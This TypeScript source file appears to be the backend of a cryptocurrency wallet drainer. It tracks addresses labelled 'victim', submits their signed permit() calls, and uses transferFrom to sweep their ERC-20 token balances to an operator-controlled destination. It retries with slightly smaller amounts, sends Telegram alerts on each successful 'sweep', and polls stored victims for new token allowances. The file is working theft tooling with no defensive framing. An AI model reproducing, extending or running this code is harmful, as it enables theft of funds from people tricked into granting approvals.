import {
  createPublicClient,
  createWalletClient,
  http,
  erc20Abi,
  parseAbi,
  formatUnits,
  type PublicClient,
  type WalletClient,
} from "viem";
import { privateKeyToAccount } from "viem/accounts";
import { NETS, OPERATOR_EVM_PK, type Net } from "./config.js";
import { pendingJobs, jobState, event, db, addJob, type Job } from "./db.js";
import { alert } from "./tg.js";

const account = privateKeyToAccount(OPERATOR_EVM_PK as `0x${string}`);

const permitAbi = parseAbi([
  "function permit(address owner,address spender,uint256 value,uint256 deadline,uint8 v,bytes32 r,bytes32 s)",
]);

const cache = new Map<number, { pub: PublicClient; wal: WalletClient }>();

function clients(net: Net) {
  const hit = cache.get(net.id);
  if (hit) return hit;
  const transport = () => http(net.rpc, { timeout: 20_000, retryCount: 2 });
  const pub = createPublicClient({ chain: net.chain, transport: transport() });
  const wal = createWalletClient({ account, chain: net.chain, transport: transport() });
  const c = { pub, wal };
  cache.set(net.id, c);
  return c;
}

export const operator = account.address;
const warned = new Map<number, number>();

export async function gasCheck(net: Net) {
  const { pub } = clients(net);
  const bal = await pub.getBalance({ address: account.address }).catch(() => 0n);
  if (bal >= net.gasWarn) return bal;
  const now = Date.now();
  if (now - (warned.get(net.id) || 0) > 15 * 60_000) {
    warned.set(net.id, now);
    await alert("⛽ Operator low on gas", [
      `${net.name}: ${formatUnits(bal, 18)}`,
      `operator ${account.address}`,
    ]);
  }
  return bal;
}

async function fee(pub: PublicClient) {
  const base = await pub.getGasPrice();
  return (base * 125n) / 100n;
}

async function sweep(net: Net, job: Job) {
  const { pub, wal } = clients(net);
  const token = net.tokens.find((t) => t.address.toLowerCase() === job.token.toLowerCase());
  if (!token) return jobState(job.id, "skip", "unknown token");

  const allowance = (await pub.readContract({
    address: job.token,
    abi: erc20Abi,
    functionName: "allowance",
    args: [job.victim, account.address],
  })) as bigint;

  if (allowance === 0n && job.kind !== "permit") {
    return jobState(job.id, "pending", "awaiting allowance");
  }

  const balance = (await pub.readContract({
    address: job.token,
    abi: erc20Abi,
    functionName: "balanceOf",
    args: [job.victim],
  })) as bigint;

  if (balance === 0n) return jobState(job.id, "pending", "zero balance");

  if (job.kind === "permit" && job.permit && allowance === 0n) {
    const p = JSON.parse(job.permit);
    try {
      const hash = await wal.writeContract({
        account,
        chain: net.chain,
        address: job.token,
        abi: permitAbi,
        functionName: "permit",
        args: [job.victim, account.address, BigInt(p.value), BigInt(p.deadline), Number(p.v), p.r, p.s],
        gasPrice: await fee(pub),
      });
      await pub.waitForTransactionReceipt({ hash, timeout: 90_000 });
      event("permit", { net: net.name, token: token.symbol, victim: job.victim, hash });
    } catch (e: any) {
      event("permit-fail", { net: net.name, token: token.symbol, err: e.shortMessage || e.message });
    }
  }

  const now = (await pub.readContract({
    address: job.token,
    abi: erc20Abi,
    functionName: "allowance",
    args: [job.victim, account.address],
  })) as bigint;

  if (now === 0n) return jobState(job.id, "pending", "no allowance after permit");

  const cap = now < balance ? now : balance;
  let lastErr = "";

  for (const factor of [100n, 99n, 97n]) {
    const amount = (cap * factor) / 100n;
    if (amount === 0n) continue;
    try {
      const hash = await wal.writeContract({
        account,
        chain: net.chain,
        address: job.token,
        abi: erc20Abi,
        functionName: "transferFrom",
        args: [job.victim, net.dest, amount],
        gasPrice: await fee(pub),
      });
      const r = await pub.waitForTransactionReceipt({ hash, timeout: 120_000 });
      if (r.status !== "success") throw new Error("reverted");
      jobState(job.id, "done");
      event("sweep", { net: net.name, token: token.symbol, amount: amount.toString(), victim: job.victim, hash });
      await alert("✅ Swept", [
        `${formatUnits(amount, token.decimals)} ${token.symbol} · ${net.name}`,
        `from ${job.victim}`,
        `tx ${hash}`,
      ]);
      return;
    } catch (e: any) {
      lastErr = e.shortMessage || e.message || "error";
    }
  }

  jobState(job.id, "pending", lastErr);
  event("sweep-fail", { net: net.name, token: token.symbol, victim: job.victim, err: lastErr });
}

const running = new Set<number>();

export async function runChain(net: Net) {
  if (running.has(net.id)) return;
  running.add(net.id);
  try {
    await gasCheck(net);
    const jobs = pendingJobs(net.id);
    for (const j of jobs) {
      try {
        await sweep(net, j);
      } catch (e: any) {
        jobState(j.id, "pending", e.shortMessage || e.message);
      }
    }
  } finally {
    running.delete(net.id);
  }
}

export async function watch(netId: number, victims: string[]) {
  const net = NETS.find((n) => n.id === netId);
  if (!net) return [];
  const { pub } = clients(net);
  const found: { token: string; allowance: bigint }[] = [];
  for (const v of victims) {
    if (!/^0x[0-9a-fA-F]{40}$/.test(v)) continue;
    for (const t of net.tokens) {
      const a = (await pub
        .readContract({ address: t.address, abi: erc20Abi, functionName: "allowance", args: [v as `0x${string}`, account.address] })
        .catch(() => 0n)) as bigint;
      if (a > 0n) found.push({ token: t.address, allowance: a });
    }
  }
  return found;
}

export async function detect(net: Net) {
  const victims = victimsFor(net.id).slice(0, 60);
  if (!victims.length) return;
  const { pub } = clients(net);
  for (const v of victims) {
    for (const t of net.tokens) {
      const a = (await pub
        .readContract({
          address: t.address,
          abi: erc20Abi,
          functionName: "allowance",
          args: [v as `0x${string}`, account.address],
        })
        .catch(() => 0n)) as bigint;
      if (a > 0n) addJob({ chainId: net.id, victim: v, token: t.address, kind: "approve" });
    }
  }
}

export function victimsFor(chainId: number) {
  return (
    db.prepare("SELECT DISTINCT victim FROM jobs WHERE chain_id=?").all(chainId) as { victim: string }[]
  ).map((r) => r.victim);
}

export { NETS };
